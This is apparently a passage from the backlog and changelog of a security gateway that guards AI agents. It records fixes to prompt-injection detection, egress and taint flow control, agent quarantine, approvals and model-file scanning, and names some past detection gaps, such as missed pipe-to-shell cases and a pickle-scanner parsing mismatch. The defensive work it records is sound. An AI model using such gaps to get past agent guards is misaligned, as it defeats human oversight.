- **B549** — [`builtin.go`](../core/app/builtin.go#L45): Code safety runs on replies and tool calls, not tool results. Tool-result text is left to CRS, which the recorded measurements show misses some pipe-to-shell cases. Add the measured report-level tool-result path and session test.
- **B616** — [`detector.go`](../plugins/coraza-detector/detector/detector.go#L139): The detector receives direction but does not pass it into inspection. CRS therefore blocks ordinary shell pipelines in tool calls. Make inspection direction-aware and add the three uncovered attack residuals from the row.
- **B615** — [`agentflow_corpus.py`](../hack/bench/agentflow_corpus.py#L42), [`ci-gate.sh`](../hack/bench/ci-gate.sh#L75): The suite omits user turns assumed by its benign notes; the backlog measurement reports 10 of 19 benign holds against a baseline of 6. Prepend those turns and refresh the generated suite/version as described in the row.
- **B617** — [`import.go`](../core/app/import.go#L116): SARIF imports can retain a claimed native catalog ID. Default untrusted imports to `CG-EXT-001` and preserve claimed IDs only with an explicit opt-in; keep imported source attribution distinct.
- **B528** — `docs/guides/` and docs workflow: Guide checks pin counts and rendered widths, and the docs check is not part of every ordinary CI path. Derive counts/layout expectations and wire the check to relevant changes.
- **B382** — [`supply-chain.html`](../adapters/inbound/console/templates/supply-chain.html#L22): The page renders configured mode without reflecting policy readiness or Kyverno enforcement, so “enforce” can overstate active protection.
- **B451** — [`views.go`](../adapters/inbound/console/views.go#L134): Console coverage is calculated separately and does not follow the core source/version semantics. Reuse the core coverage calculation.
- **B344** — [`quarantine.go`](../core/app/quarantine.go), [`quarantines.html`](../adapters/inbound/console/templates/quarantines.html): The API, hold listing and template appear to carry the hold through to the console. The remaining evidence gap is an integrated page assertion; reassess the row after confirming cold-start rendering.

### Low rows and stale-row checks

- **B11, B378, B379, B514:** Training can leave no record after a crash; scanner corpus coverage is missing for newer checks; content-based inventory recognition costs about 3× on the Go module cache; Betterleaks is tested against a fixture rather than its real binary.
- **B421, B436, B471, B497:** The Bench lacks examples for the named Unicode folds; cached-token pricing uses ordinary input pricing; the AgentDojo baseline predates later changes; PromQL is parsed but not evaluated against synthetic series.
- **B443, B429, B433, B520, B556:** CEL rules lack in-process validation; Envoy Gateway and OPA pins are behind as recorded in the row; e2e scripts duplicate cluster/log/check helpers; bounded fan-out loops have inconsistent cancellation; the internal-package architecture rule is not enforced.
- **B446, B349, B412, B521, B538:** Screenshots are stale; alert/runbook examples lack re-read-before-action guidance; ADR numbers have no reservation process; the proto comment omits the 64 KiB cap; threat-model rows omit the final verification column.
- **B315, B326, B540:** The approver is embedded in the denial reason rather than a separate field; campaign error/version/plugin-target details are not surfaced; GitHub ranking may ignore result-level SARIF severity because its documentation places that property on rules.
- **B368:** The requested per-pod audit-chain instructions already appear in [`compliance.md`](compliance.md#L159). This looks ready for closure by documenting that evidence in the row's closed paragraph.

Do not close B344, B447 or B368 solely from this static review: verify the
console rendering and Kyverno reason assertion, and record the documentation
evidence for B368 in the normal close-out entry.

The Console section belongs to the console redesign.

Closed on 2026-12-03 (ADR-0035 and ADR-0032 amendments): B14 shadow sampling, B15 route on `/v1/scan`, B16 Presidio masking, B18 `bench check --store`; B12, B17 and B20 narrowed. B23: the lifecycle follow-ups were committed.

Closed on 2026-12-04 (Phase 11 completion): B29 query-string credentials are refused on credential routes; B31 OpenAPI spec and generated Go, TypeScript and Python clients. B30 and B33 narrowed.

Closed on 2026-12-04 (AgentDojo readiness, ADR-0039): B87 approval limits are flags (`-approval-max-pending`, `-approval-retention`); B89 approval store errors are named in the verdict and counted; B93 `GET /v1/approvals/{id}`.

Closed on 2026-12-04 (AgentDojo readiness, ADR-0040, ADR-0016 amendment 2): B136 short values taint id-like arguments and short arguments; the dev replay lets no attacker privileged or egress call run in explained mode. B137 the replay is gated nightly (`make agentdojo-gate`, against a committed baseline of AgentDojo's own scores rather than a Bench suite, so AgentDojo's checkers decide and no AgentDojo data is copied into the repository).

Closed on 2026-12-06 (small fixes from the hardening review): B160 the in-memory grant ledger rechecks the budget under the lock that spends it; B163 approver keys get 403 on `/v1/scan`, `/v1/scan/message` and `/v1/toolcall` (query keys on feedback are by design, `feedback.go`, and security-critical code §3 now says so); B164 a token listed twice stops the guard and the worker at start, and tokens are compared as SHA-256 digests; B161 by B163 and B164; B166 `cookie` and `ocp-apim-subscription-key` are removed from agent requests; B169 admission denies a missing `passed`, an empty requirement list and any reported problem; B171 an unknown `flow.mode` is refused at load and treated as strict in Rego; B172 a ScanPolicy keyless `subject` is matched exactly, with a new `subjectRegExp` field that must match the whole subject, and AgentPolicy argument patterns must match the whole value; B204 the four fuzz targets run in `make fuzz`, and `make fuzz-gate` (in `make ci`) fails on a target that does not. Narrowed: B188 (the chart's guard NetworkPolicy; mTLS remains), B203 (`esc()` fixed; the SSE oracle and `FuzzCanaryReply` remain).

Closed on 2026-12-06 (medium fixes from the hardening review): B144 a reply that claims JSON but is not strict JSON is refused (502), one BOM is skipped, and a raw-text MCP reply is a tool result; B145 SSE lines end at CR, LF or CRLF and a leading BOM is stripped; B146 a JSON reply labelled as a stream is read as a document; B147 Chat `custom` calls and the nameless Responses built-ins (`local_shell`, `shell`, `computer`, `apply_patch`) are authorized; B148 a protocol key repeated in another case, or with a NUL, is a duplicate; B155 role-less Responses history items carry the model origin and never explain a value; B156 one URL reader for flow and exfil reads hosts as WHATWG and RFC 3986 parsers do, and a host that is not a plain name or IP is never on the allowlist; B159 numbers keep their digits in arguments and approval hashes, and an `arguments` string with a repeated key is refused; B179 plugin replies are validated (declared ids, span bounds, scores, message size) and the guard alone redacts, blocking what it cannot mask; B180 spans are UTF-8 byte offsets, the Python SDK gets `Request.text_spans`, and `cigua plugin verify` checks the unit; B196 the pickle scanner models the stack and memo; B197 what it cannot read is a high "not scanned" finding; B198 modelscan skips and errors are findings and picklescan runs `--strict`. Narrowed: B154 (labelling shipped; refusing hosted egress tools is Q3).

Closed on 2026-12-07 (follow-ups from the medium fixes): B211 the modelscan image installs `modelscan[h5py,tensorflow]`, so `.h5`, `.keras` and SavedModel files are scanned instead of failing as DEPENDENCY errors (the maturity gate covers Go modules, charts and published images, not pip packages in an unpublished image); B212 feedback masks a masking detector's spans itself and refuses a match without a span, never storing the plugin's redacted text; B213 the pickle scanner reads `.json` of any size and every concatenated gzip, zlib, bz2 and xz stream, and the picklescan wrapper reports "could not parse" (for files a pickle loader reads) and unreadable zip members as not scanned. Found while closing them and fixed: the modelscan image could not be built (modelscan 0.8.8 needs Python below 3.13; the image now uses 3.12, and `make plugin-images` builds both images); `pickletools` reads INT and LONG in base 10 while `pickle.loads` reads base 0, so `I0x1` ended the walk before a global, in Cigua's scanner and in picklescan (the scanner now reads them as the unpickler does, `ParserParityTest`, and walks a model file that starts with any pickle opcode, counting named globals only; the wrapper fails closed on that error); CI runs the wrapper tests against the pinned picklescan.

Closed on 2026-12-07 (easy backlog items): B72 red-team targets never follow a redirect (a 3xx stops the campaign as an unusable target, and the error shows the `Location` without its query string); B75 `cigua redteam profile` stops with exit 2 at the first unusable-target error; B84 guard shutdown waits up to 10 s for queued quarantine releases before the publishers close; B95 Model Armor no longer claims CG-PI-002; B100 the `kind` field lists `alert_delivered` and `alert_delivery_failed`; B101 the `AlertNotifier` comment describes per-channel retries and `domain.AlertDeliveryError`; B121 every HTTP server has a 2-minute `IdleTimeout`; B122 the Python `CiguaScan` has `close()` and works as a context manager; B124 the SIEM configs use the `webhook_event` receiver (the SIEM e2e passes on the pinned collector 0.166.0); B135 the credentials status box is current; B168 a broker error is logged and the agent gets a fixed reason; B175 `Admit` refuses a digest that is not `sha256:` and 64 lowercase hex characters; B215 the four unemitted event types are marked reserved in `ocsf.go` and the architecture page; B52 the admission e2e pins cosign v3.1.6. Already done: B77 (the chart's guard Role has `update` on `agentquarantines`). Stale notes closed: B63 (no caller of the old signatures is left), B70 (comment-only, already corrected), B76 (disk space on one machine), B107 and B110 (missing scratch files from an earlier run), B108 (the two commits are no longer in the history), B114 (a note that a file did not need changing). Narrowed: B133 (the repeated "scanner X failed" reason and the ignored table write error are fixed).

Closed on 2026-12-07 (maintainer decisions Q1 and Q3 of the hardening review): B154 a request that offers a provider-run egress tool (web search, web fetch, remote MCP, Gemini Google Search and URL context) is a call with server `hosted`, decided by AgentPolicy and by flow control as egress (ADR-0016 amendment 3); B193 the operator reads SecurityProfile, GatewayPolicy, AgentPolicy and AgentQuarantine from the policy namespaces only, with a scoped cache (ADR-0047). The rest of B193 is B217.

Closed on 2026-12-07 (the rest of the hardening review, wave 1): B149 a body, SSE line or NDJSON line that is one JSON string is inspected decoded; B150 multipart and urlencoded bodies are split (256 parts at most), binary parts go to the extractors; B151 JSON nested deeper than 128 levels is refused whatever the failure mode; B152 every `Content-Encoding` line is read, and a coding split over lines is refused; B153 CONNECT, `:protocol` and `Upgrade` are refused on ext_proc and the local guard; B157 argument map keys that are not shaped like field names are walked as values; B165 MCP tokens in the query, a form body or repeated `Authorization` lines are refused, with an opt-in `requireAtJwt`; B167 body-less requests on credential routes are stripped and minted at headers; B173 a rule output without a known `action` blocks; B174 `domain.CapField` caps request values at every sink; B177 local image scanners run non-root with memory, CPU, PID and `/tmp` limits; B181 plugin failures are counted per cause, and oversized-input timeouts do not count; B182 the strip set is Unicode's `Default_Ignorable_Code_Point` (generated, drift test); B183 look-alikes come from UTS #39 confusables 17.0.0; B184 `\u` escapes, JSON values and `data:` URIs are decoded and folded again; B185 and B202 ml-detectors reads every window and has a pytest suite in CI; B186 one normalizer for the guard, Bench and the agent-config scanner; B187 the window overlap is 16 KiB; B190 `guard.identityHeader` is off by default; B192 SPIFFE ids are validated at load and at match; B194 an invalid policy object keeps its last valid version and gets an `InvalidConfig` event; B195 the CRDs bound every field people write; B199 no cap hides an agent-config-scanner finding, and launchers are unwrapped; B200 Coraza fails bodies over 1,000 JSON leaves, with collision-free paths; B203 the SSE table is hand-built and `FuzzCanaryReply` runs in the fuzz gate; B205 one `modelRoles`, and a URL-reader parity test; B209 A2A contexts and tasks are bound to their identity (ADR-0048); B210 the catalog maps the OWASP LLM Top 10 2026 and ATLAS 2026.11; B217 operator and console RBAC are Roles, and the console and CLI read the policy namespaces only. Narrowed: B176 (charts pinned) and B201 (libinjection-go v0.3.7). New: B218–B229.

Closed on 2026-12-07 (the rest of the hardening review, wave 2): B170 every policy directory and ConfigMap bundle is verified against a DSSE-signed manifest of file digests before it compiles; an unsigned directory runs only with `--allow-unsigned-policy` and is coverage gap CG-POS-027, and the operator renders only bundles that verify (ADR-0045 accepted, key signing); B158 the session id comes from a signed SDK claim, the gateway or the key's task binding, a client-named session counts only under `sessionSource: client`, `unknown_session` holds a never-seen or unsigned session after untrusted content, and grant budgets count per grant and agent (ADR-0044 accepted); B178 plugins are reached over mTLS by default with each plugin's identity pinned, and plaintext only on loopback, Unix sockets or with `plaintext: true` (ADR-0046 accepted); B223 a failed or partial call on the normalized copy reaches the failure mode; B43 cloud-guardrails reports the ids a failed backend left unchecked (`checked_ids`, ADR-0046 decision 4). Narrowed: B226 (plugins declare `max_input_bytes`; the latency baseline remains). New: B231 (keyless signing), B232 (rollback after a restart), B233 (large bodies under CPU contention), B234–B238 (ADR-0044 follow-ups), B239 (plugin mTLS in the kind e2e), B240 (timing tests under load). Then B188 and B189 the ext_proc edge is served with mTLS when the guard has `-gateway-id`, and XFCC, the identity header and every `x-cigua-*` header are read only from that peer, with an Envoy-grammar XFCC parser (ADR-0042 accepted); B162, B191 and B57 the route and MCP server come from Envoy's request attributes, and both shipped gateway configs open ext_proc with mTLS, request the attributes and remove client copies of the policy headers, which answered Q2: an HTTPRoute `RequestHeaderModifier` is applied after ext_proc on Envoy Gateway v1.10.0 (ADR-0043 accepted, `hack/e2e/gateway-inputs.sh`); B206 egress entries can be scoped to a path prefix and required query values (ADR-0016 amendment 4); B207 a write with untrusted values to a `writesTo` location makes the location untrusted (ADR-0016 amendment 5); B208 encrypted reasoning items are bound to agent, session and model, and a mismatch is `CG-AG-009`, flagged by default with blocking opt-in (ADR-0049); B58 the model name is capped at every sink since B174. The nightly e2e failures since 2026-12-05 were a fixture prompt the PI ensemble blocks and runner disk; both are fixed (the disk fix is confirmed by the next nightly run). New: B241–B247.

Closed on 2026-12-07 (backlog prompts): P5 answered the affinity question of B24 and B138 (no affinity from ring_hash, maglev or grpc_initial_metadata; both rows stay open for the shared store; new B300); B278 no redacted sample store is kept (ADR-0035 amendment); B285 replaced by B297 (ADR-0050: Fickling is not shipped, picklescan stays optional); B241 the GatewayPolicy `servers` mapping is dropped (ADR-0043 amendment); B201 CRS 4.25.2 from the `lts/v4` module with `coraza/v3` and mergefs (plugin 0.3.1, Bench unchanged).; B242 the gateway-inputs e2e runs nightly in `e2e.yml` (keeps the #9726 canary). New: B298. B230 findings, SARIF, OCSF, `cigua catalog`, the MCP lookup and the `atlas` query field list the new ATLAS id first and the old one beside it (`catalog/atlas-aliases.yaml`, one line per rename; `TestATLASRenamesHaveAliases` fails a rename without one); OSCAL keeps `atlas-t0056` and `atlas-t0057` as controls with `deprecated`, `replaced-by` and `deprecated-since` props; the ATLAS version (2026.11) is on `cigua catalog --json`, the MCP lookup and OCSF `unmapped.mitre_atlas_version`. Removal is in the next minor release. B221 and B222 a RedTeamCampaign runs only in `operator.campaignNamespaces` (default the release namespace) and only with the chart's image or a digest on `operator.campaignImages` (CRD CEL rule and operator check; otherwise a Warning event `InvalidConfig`, `Ready=False` and no Workflow), the operator's Argo Workflow rights are a Role per campaign namespace, and the campaign pod runs as `cigua-redteam` with no token (ADR-0051, prompt P4). New: B299. B138 the shared flow store is built and wired (prompt P6, ADR-0041 built 2026-12-07): `adapters/outbound/flowstore/jetstream` keeps flow state and plans in NATS JetStream key-value (NATS 2.14 or later, three replicas, file storage, allow_direct off), writes with compare-and-swap so two replicas union, keys names, hashes and a MAC per record with the deployment key (`current` and `previous`), and fails closed on a lost, older or forged record; it passes `flowstoretest` against an embedded NATS server. `-flow-store=jetstream` and `guard.flowStore.backend` turn it on. The default stays memory, so run one replica or opt in. Measured on a laptop (docs/operations.md#load-baseline): one client adds 0.11 ms at p50 and 0.30 ms at p99 with one NATS replica (0.38 and 0.79 ms with three); 16 clients cut throughput by 62% and 81% (B302). B24 and B227 narrowed. New: B301, B302. B235 the parent session is part of the signed session claim (prompt P7, ADR-0044 amendment built): `act: {"sub", "sid"}` names the parent and `txn` the root, a claim without them still verifies (the first openssl vector is unchanged; a second covers the parent), and another agent's parent needs that agent's AgentPolicy to list the claim's key. A client-named parent counts only under `sessionSource: client`, or in a gateway or key session for the caller's own identity when the flow store already holds live state for it in the parent (memory and JetStream, `flowstoretest`). Decisions record `parent_source`. `/v1/plans` takes its session from the claim or the key's task binding. B139 closed with it: the proxy and ext_proc take another identity's parent from the signed claim. B234 widened. New: B303.

Closed on 2026-12-07 (console UI/UX): B40 an approval tool with no `toolClasses` entry is a `CG-POS-028` risk in `cigua coverage`, on the agent page and in the agents list; B238 `sessionSource: client` is a medium `CG-POS-028` risk in the same places; B249 findings facet 13 indexed fields and decisions 8, and unindexed fields stay query-only; B250 the agent page rates its agents' tool calls and results under the default profile and links the routes that run another profile (a per-agent `cigua coverage` would repeat the profile report, because the guard picks a profile per route, never per agent; see B307); B253 `cigua ui --views-file`, `cigua-worker -views-file` and the Helm `views:` value add your own saved views, a shipped name is refused, and the file is checked at startup. B252 narrowed: red-team risk over time and Bench history are charted.

Closed on 2026-12-07 (Scan API correctness, prompt P12): B129 quarantine, release, grants, feedback reports and reviews and suppression removal are validated before their audit record, and a write that fails after it gets a `.refused` record; B130 `GET /v1/quarantine` lists only the key's agents; B131 bodies over the limit answer 413, a malformed decision body 400, early tool-call blocks are full verdicts with a `request_id` (no decision is recorded, so `decision_id` stays empty), facet keys are `value` and `count`, and lists are `[]` or `{}`, never `null` (spec and clients updated); B78 the per-agent plan limit answers 429 (a full plan store stays 503); B90 a failing approval store answers 503 on listing; B50 `FeedbackStore.Put` checks a case version, so the second of two concurrent reviews gets 409 (the file store's check holds within one process); B51 a denial without a reason is refused in `ApproveToolCalls`. With a shared quarantine store the release is checked by the delete itself, because the store's list is a cache, so a release of an agent that is not quarantined there leaves a `.refused` record. Stale note closed: B109 (the git stash it names is gone). New: B314, B315.

Closed on 2026-12-07 (guard robustness): B64 a buffered reply over `DecodeLimits.MaxBytes` as received, encoded or not, is refused with 413 like one that decodes past the limit, and the local guard reads at most one byte past it; B94 when one window fails, the detections of the windows that answered still count, the detector is still failed, and oversized content still blocks whatever the failure mode (T129); B220 an empty body (length 0) on a provider path is nothing to inspect, white space or a BOM alone stays refused, and credential routes still strip and mint; B246 `normText` runs to a fixed point (at most four passes), with an idempotence test over the confusables and styled tables and the `FuzzFlowAssess` seed committed; B56 `Engine.Response` takes the model from the path only for an LLM request format. New: B317.

Closed on 2026-12-07 (Python SDK integrations): B115 the LiteLLM guardrail holds a streamed reply until it ends and inspects it whole before the first chunk is sent (`max_stream_bytes`, 4 MiB, fails closed beyond); B120 OpenAI Agents tool guardrails ask the AgentPolicy before a function tool runs and replace its output with the redacted text or a notice (`cigua_tool_guardrails`, openai-agents 0.3.3 or later). Narrowed: B116 (`CiguaScan.scan_message` and one shared `message()` helper; LiteLLM calls and replies and the OpenAI Agents input are inspected whole, so images, audio, files and reply tool calls are covered there; the other hooks remain). B118 is unchanged: LiteLLM still rescans the history on each call, now in one request per call instead of one per text. New: B318, B319, B320.

Closed on 2026-12-07 (red teaming): B41 RedTeamCampaign `spec.maxProbeErrors` and `spec.refusalStatuses`, bounded and CEL-checked against the CLI, render as `--max-probe-errors` and `--refusal-status`, with `status.errored` and `recentRuns[].errored`; B113 a report without `risk` or `passed` is `NoReport`; B71 a 2xx reply with no text and no tool call is an errored probe, provider filter stops stay refusals, and HTTPTemplate refuses non-JSON replies and missing values at `--response-path`; B271 the attack library is versioned and recorded in reports and attestations, and the Rego gate fails on a baseline report from another version unless `--accept-library-change` (T207). New: B324, B325, B326.

Closed on 2026-12-07 (alert delivery): B102 alert rules are evaluated four at a time; B105 every failed delivery attempt is an `alert_delivery_failed` event, and its count and next time are restored at start, so the retry limit holds across restarts; B106 a channel URL with user info stops the store at start with a pointer to `headersEnv`; B45 Jira, GitHub and ServiceNow file each ticket under a hashed ticket key (a label, or `correlation_id`) and look it up before every create, so a create with an unknown outcome is retried safely (ADR-0030 amendment, T159, T160). New: B321, B322, B323, B327.

Closed on 2026-12-07 (scanners, CLI and tooling): B224 the agent-config scanner unwraps PowerShell `-EncodedCommand`, `npm exec`, `pnpm dlx`, `yarn dlx` and `bun x`, also after the manager's own flags; B218 `sourceTrust` reads hosts with `parseWebURL`, and the worse of two parser readings counts; B228 `make lint` builds golangci-lint with go.mod's toolchain and rebuilds a stale binary; B263 `FuzzReceive` runs in `make fuzz` with a seed corpus, and malformed scan events are a 400; B133 fetched findings name the pinned reference, and the inventory uses the scanner's MCP reader (`core/app.MCPServers`), so it sees `~/.claude.json` per-project servers; B264 tokenizer JSON `chat_template` fields get the GGUF template check (T133, T194, T202). New: B328 to B333.

Closed on 2026-12-08 (docs cleanup): the Phase 11 review's editing notes at the end of `docs/architecture.md` were folded into the pages they target, checked against the current code, and removed; `make ci` runs the installer and CI template tests (`actions-test`). New: B334.

Closed on 2026-12-08 (kill switch, task plans and plugin health): B80 a quarantine store read error keeps the last list, and a guard that has never read it holds every agent identity (T210); B83 a re-quarantine lists its own time (`cigua.dev/quarantined-at`); B82 expiry releases reach the audit log; B81 the end of a hand-made AgentQuarantine is recorded once and the resource is marked, not deleted; B79 `-plan-ttl`, `-plan-max` and `-plan-max-per-agent` (chart `guard.plans`) set the plan registry and size the JetStream plan store; B85 only a timeout at the detector's own deadline degrades a plugin (`ports.ErrDetectorDeadline`). New: B342 to B345.

Closed on 2026-12-08 (Python SDK follow-ups): B320 LiteLLM replies carry the system prompt and model; B318 LiteLLM blocks are interventions (400); B117 withheld Claude tool outputs keep their shape constants; B119 the hooks are tested against the real frameworks nightly; B123 a retried request fails closed (the same approval, single-use grants) and needs no idempotency key. Narrowed: B116 (the Semantic Kernel and Claude prompts are text only; LlamaIndex blocks given only by a local path), B118 (duplicate findings for a structured output that does not pass; LiteLLM's whole-history rescan is kept on purpose), B319 (needs a guard-side stream mode). New: B346, B347, B348.

Closed on 2026-12-08 (approvals and Scan API errors): B314 refusals carry an error kind mapped once, and acting on yourself is 403 on every route; B86 the Kubernetes store lists ToolApprovals by agent label and prunes finished ones; B91 a write that fails after its audit record is recorded as `.unknown`; B92 the fake approval store versions writes. Narrowed: B88 (two identical first calls can both stay on Kubernetes; a failed withdrawal), B305 (three JSON writers wait for the console redesign). New: B349, B350.

Closed on 2026-12-08 (cloud guardrails): B96 coverage follows what each backend checks for the content and the configured detection lists (T220); B97 one provenance-based trust rule for every backend (T221); B44 Model Armor and Bedrock input is chunked within their limits; B98 one circuit per quota; B99 a drain delay after NOT_SERVING, and health Watch streams no longer hold the shutdown. New: B351 to B357.

Closed on 2026-12-08 (alert delivery and red team follow-ups): B327 alert error text can't pass as a marker; B104 rules that outlive the retention are refused at start; B103 Slack and Teams repeat only when the request never arrived; B323 GitHub ticket keys in the issue body and same-host paging; B74 the probe error budget stops a run; B73 timeouts stay retried within that budget; B324 baselines name their attack library; B325 reports record the probe set digest; B111 Workflow RBAC bounds who posts a campaign result (T216); B112 the operator watches campaign Workflows. Reviewed and kept open: B321, B322. New: B358, B359.

Closed on 2026-12-08 (guard request formats): B48 `oauth_token` and `subscription-key` refused in the query; B49 a redaction of a SigV4-signed body blocks, and AWS credential routes sign the redacted body (T208); B55 a method without `jsonrpc` is refused on MCP and A2A routes; B59 non-strict JSON request bodies are refused everywhere; B60 A2A methods read by name and single-protocol routes; B61 structural keys inspected inside tool results and JSON-RPC; B62 decoded text inspected as text. New: B360 to B366.

Opened on 2026-12-08 (console redesign, ADR-0052): B335 to B341, moved on 2026-12-18 to the [feature backlog](roadmap.md#feature-backlog), since none is a defect: B335, B336, B337, B339 and B341 are there; B338 is decided by B624 (the console writes nothing beyond approvals and feedback reviews) and B340 is B620.

Closed on 2026-12-09 (installer, SIEM configs and chart): B46 sink headers from a Secret (`CIGUA_SINK_HEADERS_ENV`, `*.sinkHeaders`), URL credentials kept and the move documented (T222); B127 install-cigua.sh installs the pickle scanner, python3 in the templates, Tekton on the worker image; B128 SIEM collector TLS, a Kubernetes manifest with TLS always on, a queue volume and a NetworkPolicy, `CIGUA_SINK_CA_FILE` and `*.sinkCA` (T223); B216 `guard.auditLog` in the chart. New: B367 to B372.

Closed on 2026-12-09 (scanners and flow control): B333 one launch reader for the scanner and the inventory; B328 one MCP config recognition; B244 files written by redirect or tee are marked, in every path spelling; B331 IPv4 shorthand hosts read as addresses; B330 Jinja names built from parts; B329 `.jinja` chat templates; B265 safetensors headers validated. New: B373 to B381.

Closed on 2026-12-10 (operator optional watches): B359 the operator runs without Kyverno, and a ScanPolicy that nothing enforces reports `KyvernoNotInstalled` instead of Ready (T230, T231); B358 watches on optional CRDs start from Reconcile, so Argo or Kyverno installed later is watched without a restart. New: B382 to B386.

Closed on 2026-12-10 (CI and test tooling): B132 TypeScript and Python client tests in CI on the minimum and current runtimes; B254 core coverage floor 92% with behaviour tests; B295 Rego coverage gate in `make policy-test` and CI; B296 perf gate for gRPC plugins and guard overhead as same-run ratios (T226); B332 launcher and tokenizer-template cases in the scanner corpus. New: B387 to B394.

Closed on 2026-12-10 (developer docs): B291 guides 11 to 13 (sign and verify with tamper detection, the findings and decisions search, media inspection), run by `make docs-test`. Narrowed: B293 (only the plugin contract reference is still hand-written), B294 (vendor adapters and a runnable wire-format demo). New: B395 to B413.

Closed on 2026-12-10 (package guard runners): B373 the package guard reads package runners with the launch reader's table, so `pnpm dlx`, `yarn dlx`, `npm exec`, `bun x`, `bunx`, `pnpx` and `uv tool run` are checked and `npx --package`, `uvx --from` and `uvx --with` name the right packages; B381 one offset tokenizer and one ASCII check. New: B414 to B420.

Closed on 2026-12-10 (detection robustness): B219 Cherokee, Coptic and Lisu look-alikes folded from UTS #39, with the confusables table drift-checked (`make unicode-check`); B225 five more ATLAS techniques mapped; B226 timeouts degrade a plugin only when a liveness check also fails (T224); B233 one detector timeout per window up to ten (T225); B240 three timing tests independent of machine speed. New: B421 to B425.

Closed on 2026-12-10 (v1.0 hardening): B37 strict `fips140=only` (OSCAL UUIDs are version 4 from SHA-256, test secrets meet the 112-bit HMAC floor, `make test-fips-only` in CI). Narrowed: B36 (the first CI run of the components job's cluster rows), B283 (build v1 per ADR-0066 after B35 and B307). New: B426 to B433.

Closed on 2026-12-10 (guard streams and limits): B360 bytes read as text as lenient UTF-8 readers read them; B68 stream event ends found as bytes arrive; B66 duplicate keys by a byte scanner, one decode per event; B67 more provider token fields counted; B65 the event cap kept fixed; B317 one request limit (32 MiB, `-max-request-bytes`, `guard.maxRequestBytes`); B61 streams skip constants only in a provider's envelope; B69 Gemini chunk arrays read as streams; B276 windowed release for Gemini, Cohere and Bedrock streams. New: B434 to B441.

Closed on 2026-12-10 (priority correctness fixes): B395 `cigua admit` sends empty lists and admission.rego reads null lists as empty, so a null requirement no longer skips the check; B426 failureModes keys and values checked by CEL rules and `ToDomain`, with `domain.Directions()` as the one list; B427 SigV4 returns an error for a secret too short for strict FIPS mode, checked at credential load. New: B442 to B445.

Closed on 2026-12-10 (posture and metrics): B304 coverage from the newest release's scorecards; B308 the operator publishes coverage and protection findings in PolicyReports; B383 inventory runs without the PolicyReport CRD; B384 ScanPolicy Ready follows Kyverno; B385 ArgoNotInstalled when the Argo CRDs go away; B248 flow-control and approval metrics. New: B446 to B458.

Closed on 2026-12-10 (CLI and release fixes): B396 the local guard's action header is the stricter of both legs; B397 one facets presenter for the CLI and the API; B398 a read-only store open for readers; B401 Scan API and CLI consistency; B402 bom's FlagSet; B403 extractor images released; B405 image tags without the v; B406 A-adr notes name an ADR that exists; B407 `--target-plugin`; B408 campaign API descriptions; B409 inventory and posture flags; B411 conformance fixtures checked. New: B459 to B467.

Closed on 2026-12-10 (agent flow control): B307 `AgentPolicy.spec.profile` deprecated, not wired (ADR-0066 amendment); B303 every signed earlier actor counts for flow control (ADR-0044 amendment 2); B141 taint mode holds an identifier no content carried (ADR-0016 amendment 6). Narrowed: B142 the attacks are built, their runs remain; B140 admission, CI and red-team gates are typed, runtime, posture and bench remain. New: B469 to B475.

Closed on 2026-12-10 (agent identity and bindings): B232 a restarted guard refuses an older signed policy bundle (`-policy-state`, ADR-0045 amendment 2); B243 Gemini and Bedrock Converse reasoning bound (ADR-0049 amendment); B237 grant counters of another session collected; B234 the Go and TypeScript SDKs sign session claims as the Python SDK does, on shared vectors. Narrowed: B227 ListTasks replies scoped and A2A bindings shared through JetStream; B236 `a2aBinding: session` built, the connection source designed (ADR-0044 amendment 3). B231 stays key-only with a plan (ADR-0045 amendment 3). New: B476 to B484.

Closed on 2026-12-10 (engine features): B214 asset persistence goes through `ports.AssetStore` (`inventory.AIAssets`, called by `app.DiscoverAssets`); B260 `detector: auto` resolved by `app.SelectDetectors` when the guard loads its profiles. Narrowed: B282, the `FindingImporter` port and the SARIF 2.1.0 importer (`cigua import sarif`) are built. New: B485 to B492.

Closed on 2026-12-10 (calibration and feedback): B280 a detector score histogram per id and route, with a chart drift alert and dashboard panels. Narrowed: B281 two-reviewer quorum for high-severity ids, reporter bursts and label flips, and no accepting a contradiction of an accepted case; B279 `cigua bench calibrate` turns sweeps into a SecurityProfile threshold change to review. New: B493 to B499.

Closed on 2026-12-10 (session assessment): B24 session features shared across guard replicas in the JetStream flow store's `<bucket>-sessions` bucket (ADR-0041 amendment 5). Narrowed: B25 Responses `conversation` ids and `previous_response_id` link turns into one session, and `CG-MT-003` lets strict profiles refuse provider-held history; B28 the `ResponsePlaybook` slice of 18.6 is built (T113 live); B27 a session profile sends its floor to detectors as `report_floor`. New: B500 to B507.

Closed on 2026-12-10 (follow-ups 1): B456 posture published when the policy review fails; B449 posture reports emptied when a namespace has no findings left; B450 `CiguaPostureFindingsUnpublished` alert; B444 unknown directions refused (`domain.ParseDirection`); B460 `/v1/scan/message` and `/v1/plans` use `actingAgent`; B461 posture summary on stderr; B462 `cigua scan` checks `--format` first; B445 no retry of an unbuildable cloud-guardrails request; B465 `GRPCTarget.Close`; B474 refused nested actors named by path; B483 ASCII-only key trim with shared vectors; B484 the Go SDK's key name pattern pinned. Narrowed: B434, the shipped Envoy, Envoy Gateway and ext_proc limits match the 32 MiB request limit. New: B508 to B513.

Closed on 2026-12-11 (scanner and intel wrappers): B267 Betterleaks wrapper for CG-SC-005, Gitleaks rejected (no release since 2026-03-21); B268 Hugging Face provenance inventory source and posture rule CG-POS-029; B277 narrowed to MITRE ATLAS (`hack/catalog-diff` in the intel workflow). B266 (re-check recorded), B269 and B270 stay open: each needs model weights or a Bench run.

Closed on 2026-12-11 (SDK and docs): B88 approval request names unique per call and generation; B118 Scan API `parts`, one recorded scan per tool output (ADR-0072); B116 structured inspection in the LlamaIndex, Semantic Kernel and Claude Agent SDK hooks; B293 plugin-contract reference generated by refgen. Narrowed: B319 (the client never windows; `/v1/scan/stream` designed, not built), B294 (guide 20 adds an alert channel).

Closed on 2026-12-11 (follow-ups 2): B437 any Anthropic `_tool_result` block is a tool result; B508 grounding capped at 64 KiB per detector call (`grounding_truncated`); B466 ext_proc `x-cigua-action` from the stricter of both legs; B493 `/v1/toolcall` verdicts counted; B509 `domain.ParseProtocol` on the Scan API; B501 create-only playbook quarantine; B502 playbooks observe the guard's own findings; B510 `cigua_policy_review_failed` and `CiguaPolicyReviewFailing`; B479 `internal/atomicfile` shared by every file store; B512 ASCII-only HMAC key trim (`internal/keyfile`); B513 already git-ignored by `sdk/typescript/.gitignore` since 2026-12-04.

